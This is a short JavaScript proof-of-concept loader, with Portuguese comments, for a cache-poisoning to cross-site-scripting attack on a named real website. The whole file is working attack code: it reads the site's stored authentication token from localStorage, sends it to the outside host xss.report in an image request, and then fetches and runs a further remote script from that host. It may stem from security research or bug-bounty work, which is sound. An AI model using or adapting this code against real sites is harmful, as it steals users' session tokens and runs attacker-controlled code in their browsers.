/* Loader PoC - cache poisoning XFH -> XSS (brasilescola.uol.com.br)
   Executado como modulo cross-origin a partir do host envenenado.
   Envia o JWT do localStorage para o xss.report e dispara o payload. */
(function () {
  var token = '';
  try {
    token = localStorage.getItem('persist:brasilescola.auth.token') || '';
  } catch (e) {
    token = 'ERR:' + e.name;
  }

  // 1) callback com o token no query string
  var img = new Image();
  img.src = 'https://xss.report/c/d4rf?token=' + encodeURIComponent(token) + '&r=' + Math.random();

  // 2) carrega o payload do xss.report (dispara o hit)
  var s = document.createElement('script');
  s.src = 'https://xss.report/c/d4rf';
  document.head.appendChild(s);
})();
